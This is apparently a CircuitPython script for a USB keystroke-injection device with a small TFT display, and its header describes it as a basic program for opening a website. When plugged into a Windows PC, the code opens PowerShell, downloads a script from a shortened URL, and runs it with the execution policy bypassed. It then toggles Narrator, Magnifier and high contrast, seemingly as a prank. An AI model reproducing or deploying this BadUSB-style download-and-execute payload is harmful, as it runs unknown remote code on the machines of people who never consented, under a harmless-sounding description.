# Basic Program to open any website Link,
# Code also display some text on TFT screen
# This code works for Windows based PC/Laptop but can be modified for Other OS
import time
import os
import usb_hid
import digitalio
import board
import busio
import terminalio
import displayio
from adafruit_display_text import label
from adafruit_hid.keyboard import Keyboard, Keycode
from keyboard_layout_win_fr import KeyboardLayout
from adafruit_st7789 import ST7789

# Declare some parameters used to adjust style of text and graphics
BORDER = 12
FONT_SCALE = 7

BACKGROUND_COLOR = 0x000000
GOOD_BACKGROUND_COLOR = 0x1B5E20
GOOD_FOREGROUND_COLOR = 0x66BA6B
GOOD_TEXT_COLOR = 0xFFFFFF


# Release any resources currently in use for the displays
displayio.release_displays()

tft_clk = board.GP10 # must be a SPI CLK
tft_mosi= board.GP11 # must be a SPI TX
tft_rst = board.GP12
tft_dc  = board.GP8
tft_cs  = board.GP9
tft_bl  = board.GP13 #GPIO pin to control backlight LED
spi = busio.SPI(clock=tft_clk, MOSI=tft_mosi)

#define led (as backlight) pin as output
led = digitalio.DigitalInOut(tft_bl)
led.direction = digitalio.Direction.OUTPUT
led.value=True

# Make the displayio SPI bus and the GC9A01 display
display_bus = displayio.FourWire(spi, command=tft_dc, chip_select=tft_cs, reset=tft_rst)
display = ST7789(display_bus, rotation=270, width=240, height=135,rowstart=40, colstart=53)

# Make the display context
splash = displayio.Group()
display.show(splash)

color_bitmap = displayio.Bitmap(display.width, display.height, 1)
color_palette = displayio.Palette(1)
color_palette[0] = BACKGROUND_COLOR

bg_sprite = displayio.TileGrid(color_bitmap, pixel_shader=color_palette, x=0, y=0)
splash.append(bg_sprite)

# This function creates colorful rectangular box
def inner_rectangle(color):
    # Draw a smaller inner rectangle
    inner_bitmap = displayio.Bitmap(display.width - BORDER * 2, display.height - BORDER * 2, 1)
    inner_palette = displayio.Palette(1)
    inner_palette[0] = color
    inner_sprite = displayio.TileGrid(inner_bitmap, pixel_shader=inner_palette, x=BORDER, y=BORDER)
    splash.append(inner_sprite)

#Function to print data on TFT
def print_onTFT(text, x_pos, y_pos, color, scale): 
    text_area = label.Label(terminalio.FONT, text=text, color=color)
    text_group = displayio.Group(scale=scale,x=x_pos,y=y_pos)
    text_group.append(text_area)  # Subgroup for text scaling
    splash.append(text_group)
    
print_onTFT("...", 60, 50, GOOD_TEXT_COLOR, FONT_SCALE)

try:
    keyboard = Keyboard(usb_hid.devices)
    keyboard_layout = KeyboardLayout(keyboard)
    time.sleep(1)
    keyboard.send(Keycode.WINDOWS, Keycode.R)
    time.sleep(1.2)
    keyboard_layout.write('powershell -noexit')
    keyboard.send(Keycode.ENTER)
    time.sleep(2)
    
    keyboard_layout.write("iwr 'https://urls.fr/RL0Xpx' -OutFile 'script_powershell_auto.ps1'")
    keyboard.send(Keycode.ENTER)
    
    time.sleep(0.5)
    
    keyboard_layout.write("powershell -ExecutionPolicy Bypass -File 'script_powershell_auto.ps1'")
    keyboard.send(Keycode.ENTER)
    
    time.sleep(0.3)
    
    keyboard_layout.write("exit")
    keyboard.send(Keycode.ENTER)
    
    time.sleep(0.3)
    
    #Narrateur
    keyboard.send(Keycode.WINDOWS, Keycode.CONTROL, Keycode.ENTER)
    
    #Loupe
    for i in range(20):
        time.sleep(0.2)
        keyboard.send(Keycode.WINDOWS, Keycode.KEYPAD_PLUS, Keycode.KEYPAD_PLUS)
    
    #haut contraste
    time.sleep(0.4)
    keyboard.send(Keycode.ALT, Keycode.SHIFT, Keycode.PRINT_SCREEN)
    time.sleep(1.2)
    keyboard.send(Keycode.ENTER)
    
    keyboard.release_all()
    
except Exception as ex:
    keyboard.release_all()
    raise ex

color_palette[0] = GOOD_BACKGROUND_COLOR
inner_rectangle(GOOD_FOREGROUND_COLOR)
print_onTFT("DONE !", 40, 65, GOOD_TEXT_COLOR, FONT_SCALE)
time.sleep(10)